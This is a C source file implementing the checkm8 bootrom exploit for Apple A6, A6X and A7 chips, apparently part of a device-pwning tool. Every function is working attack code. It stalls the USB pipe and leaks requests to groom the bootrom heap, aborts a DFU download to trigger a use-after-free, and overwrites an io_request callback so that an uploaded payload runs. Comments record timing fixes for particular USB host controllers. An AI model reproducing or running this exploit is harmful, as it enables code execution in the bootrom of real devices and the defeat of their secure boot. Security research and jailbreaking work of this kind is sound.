/* A6 / A6X / A7 (s5l8950x / s5l8955x / s5l8960x) checkm8.
 * Faithful port of iPwnder32-dora's checkm8_32 flow (dora2ios): A6/A6X use the
 * 32-bit state (state32), A7 uses state64. The exploit sequence was verified
 * 1:1 against live USB traces of dora pwning an A6X and an A7; the payloads are
 * built from source (axi0mX checkm8_armv7/arm64, PWND:[checkm8]) via payload.c.
 * Runs on the shared usb.c layer. */
#include "checkm8_a6_a7.h"
#include "dfu.h"
#include "payload.h"
#include "util.h"
#include <stdio.h>
#include <string.h>
#include <unistd.h>

/* Nanoseconds to let the setup download run before aborting it (dora passes
 * 100ns to its async-cancel). Exposed for bench tuning via PWNAGE_CHECKM8_SETUP_ABORT_NS. */
static unsigned g_setup_abort_ns = 100;

static unsigned char blank[DFU_MAX_TRANSFER_SZ];
static unsigned char dora_payload[0x1000];
static size_t dora_payload_len;
static unsigned char dora_overwrite[48];
static size_t dora_overwrite_len;

/* The device never completes the overwrite-offset push: Linux sees a stall, macOS a timeout. */
static bool
dora_push_ok(const usb_handle_t *h, int r) {
	return r == LIBUSB_ERROR_PIPE || (h->macos_flow && r == LIBUSB_ERROR_TIMEOUT);
}

/* The payload, and the io_request overwrite whose callback
 * points at insecure_memory_base, where the payload runs. */
static bool
dora_build_payload(const device_config_t *cfg) {
	bool a7 = (cfg->chip_flags & CHIP_ARM64) != 0;

	dora_payload_len = a7 ? build_arm64_checkm8_payload(cfg, dora_payload, sizeof(dora_payload))
	                    : build_armv7_checkm8_payload(cfg, dora_payload, sizeof(dora_payload));
	dora_overwrite_len = a7 ? 48 : 28;
	memset(dora_overwrite, 0, dora_overwrite_len);
	put_le(dora_overwrite + (a7 ? 32 : 20), cfg->cm8.insecure_memory_base, a7 ? 8 : 4);
	return dora_payload_len != 0;
}

static bool
dora_stall(usb_handle_t *h) {
	if(usb_req_stall(h) != LIBUSB_ERROR_PIPE) {
		fputs("ERROR: Failed to stall pipe.\n", stderr);
		return false;
	}
	usleep(100);
	return true;
}

/* With the pipe stalled, every leak must time out. */
static bool
dora_leak(usb_handle_t *h, uint16_t len) {
	if(usb_req_leak(h, len) != LIBUSB_ERROR_TIMEOUT) {
		fputs("ERROR: Failed to create heap hole.\n", stderr);
		return false;
	}
	return true;
}

/* dora heap() for A6: stall, config_large_leak VERIFIED leaks, punch the final hole. */
static bool
dora_heap(usb_handle_t *h, const device_config_t *cfg) {
	size_t i;

	DBG("checkm8: heap groom\n");
	if(!dora_stall(h)) {
		return false;
	}
	for(i = 0; i < cfg->cm8.config_large_leak; ++i) {
		if(!dora_leak(h, USB_LEAK_LEN)) {
			return false;
		}
	}
	return dora_leak(h, USB_NO_LEAK_LEN);
}

/* dora heap() for A7: stall, config_large_leak async leaks (unchecked), the final hole. */
static bool
dora_heap_fast(usb_handle_t *h, const device_config_t *cfg) {
	size_t i;

	DBG("checkm8: heap groom (async leaks)\n");
	if(!dora_stall(h)) {
		return false;
	}
	for(i = 0; i < cfg->cm8.config_large_leak; ++i) {
		usb_req_leak_cancel(h, USB_LEAK_LEN, 100000);   /* dora usb_req_leak_fast */
	}
	return dora_leak(h, USB_NO_LEAK_LEN);
}

/* Measure the aborted 0x800 download, retrying until a valid multiple of 0x40
 * under max_val; returns sent (>= 0) or -1 on exhaustion. */
static int
dora_measure(usb_handle_t *h, int max_val) {
	unsigned char buf[DFU_MAX_TRANSFER_SZ];
	int sent, tries = 0;

	memset(buf, 'A', sizeof(buf));
	sleep_ms(1);
	sent = usb_async_cancel(h, DFU_REQ_OUT, DFU_DNLOAD, 0, 0, buf, sizeof(buf), g_setup_abort_ns);
	DBG("checkm8: UaF sent=0x%x\n", sent);
	while(sent >= max_val || sent < 0 || (sent % 0x40) != 0) {
		if(++tries > 300) {
			fputs("ERROR: Could not get a valid partial send.\n", stderr);
			return -1;
		}
		sleep_ms(1);
		usb_ctrl(h, DFU_REQ_OUT, DFU_DNLOAD, 0, 0, buf, 64, 100);
		sleep_ms(1);
		sent = usb_async_cancel(h, DFU_REQ_OUT, DFU_DNLOAD, 0, 0, buf, sizeof(buf), g_setup_abort_ns);
		DBG("checkm8: UaF retry %d sent=0x%x\n", tries, sent);
	}
	return sent;
}

/* dora state32() (A6): pad the overwrite offset to a constant, stall, then CLR_STATUS
 * (dora's "abort"). */
static bool
dora_state32(usb_handle_t *h, const device_config_t *cfg) {
	int pad = (int)cfg->cm8.config_overwrite_pad, sent = dora_measure(h, pad), newval;

	if(sent < 0) {
		return false;
	}
	newval = pad - sent;
	DBG("checkm8: pad 0x%x\n", newval);
	if(!dora_push_ok(h, usb_ctrl(h, 0, 0, 0, 0, blank, (uint16_t)newval, 10))) {
		fputs("ERROR: Failed to push forward overwrite offset.\n", stderr);
		return false;
	}
	usleep(100);
	/* ipwnder_lite ignores this result on macOS. */
	if(usb_ctrl(h, DFU_REQ_OUT, DFU_CLR_STATUS, 0, 0, NULL, 0, 10) != 0 && !h->macos_flow) {
		fputs("ERROR: Failed to clear the DFU status.\n", stderr);
		return false;
	}
	return true;
}

/* state64() (A7): pad the overwrite to a CONSTANT total (config_overwrite_pad) for any
 * measured `sent`, spray inside, CLR_STATUS, re-enumerate. dora's original branch table
 * only reaches 0x5c0 for sent < 0xc0 (0x00/0x40/0x80); its sent>=0xc0 branch lands at
 * 0x640 instead, so the overwrite misses by 0x80. Hosts that buffer more of the
 * aborted DNLOAD before the async cancel fires report large `sent` (AMD xHCI
 * returns 0x100-0x140) and hit exactly that case — which is why A7 failed on AMD
 * while A6/A6X, whose formula is already constant-total (0x640 - sent), succeeded
 * on the same machine. Collapse to one plateau the way A6 does. */
static bool
dora_state64(usb_handle_t *h, const device_config_t *cfg) {
	int pad = (int)cfg->cm8.config_overwrite_pad, sent = dora_measure(h, pad), newval;

	if(sent < 0) {
		return false;
	}
	newval = pad - sent;
	DBG("checkm8: pad 0x%x\n", newval);
	if(!dora_push_ok(h, usb_ctrl(h, 0, 0, 0, 0, blank, (uint16_t)newval, 100))) {
		fputs("ERROR: Failed to push forward overwrite offset.\n", stderr);
		return false;
	}
	usleep(100);
	if(!dora_heap_fast(h, cfg)) {
		return false;
	}
	usb_ctrl(h, DFU_REQ_OUT, DFU_CLR_STATUS, 0, 0, NULL, 0, 10);   /* result ignored, like dora */
	usleep(100);
	return true;
}

/* Shared tail: reconnect, groom, overwrite the task struct, upload, re-enumerate. */
static bool
dora_finish(usb_handle_t *h) {
	DBG("checkm8: reconnect\n");
	if(!usb_reconnect(h, USB_NO_RESET, 0.5, USB_EXPLOIT_TIMEOUT)) {
		fputs("ERROR: Failed to reconnect.\n", stderr);
		return false;
	}

	DBG("checkm8: overwrite groom\n");
	if(!dora_stall(h) || !dora_leak(h, USB_LEAK_LEN)) {
		return false;
	}

	DBG("checkm8: overwrite\n");
	if(usb_ctrl(h, 0, 0, 0, 0, dora_overwrite, (uint16_t)dora_overwrite_len, 100) != LIBUSB_ERROR_PIPE) {
		fputs("ERROR: Failed to overwrite task.\n", stderr);
		return false;
	}

	DBG("checkm8: payload upload (%zu bytes)\n", dora_payload_len);
	dfu_send(h, dora_payload, dora_payload_len, 100);

	DBG("checkm8: execute\n");
	if(!usb_reconnect(h, USB_RESET, 0.5, USB_EXPLOIT_TIMEOUT)) {
		fputs("ERROR: Failed to reconnect.\n", stderr);
		return false;
	}
	return true;
}

static bool
dora_checkm8(usb_handle_t *h, const device_config_t *cfg) {
	if(!dora_build_payload(cfg)) {
		fputs("ERROR: Failed to build payload.\n", stderr);
		return false;
	}
	if(cfg->chip_flags & CHIP_ARM64) {
		/* dora re-presents via USBDeviceReEnumerate after state64, NOT a bus reset: a
		 * libusb_reset_device would wipe the leak groom before the overwrite lands.
		 * Re-acquire without resetting (as A6X does). */
		return dora_state64(h, cfg) && dora_finish(h);
	}
	if(!dora_heap(h, cfg)) {
		return false;
	}
	DBG("checkm8: reset\n");
	if(!usb_reconnect(h, USB_RESET, 0.0001, USB_EXPLOIT_TIMEOUT)) {
		fputs("ERROR: Failed to reconnect.\n", stderr);
		return false;
	}
	return dora_state32(h, cfg) && dora_finish(h);
}

bool
checkm8_a6_a7_pwn(usb_handle_t *handle, const device_config_t *cfg) {
	g_setup_abort_ns = env_u("PWNAGE_CHECKM8_SETUP_ABORT_NS", 100);
	puts("*** checkm8 exploit by axi0mX ***");
	DBG("checkm8: dora flow (setup abort %u ns)\n", g_setup_abort_ns);
	if(!usb_require_old_scheme(handle, cfg)) {
		return false;
	}
	if(!usb_acquire(handle, USB_EXPLOIT_TIMEOUT)) {
		return false;
	}
	return dora_checkm8(handle, cfg) && handle->pwned;
}
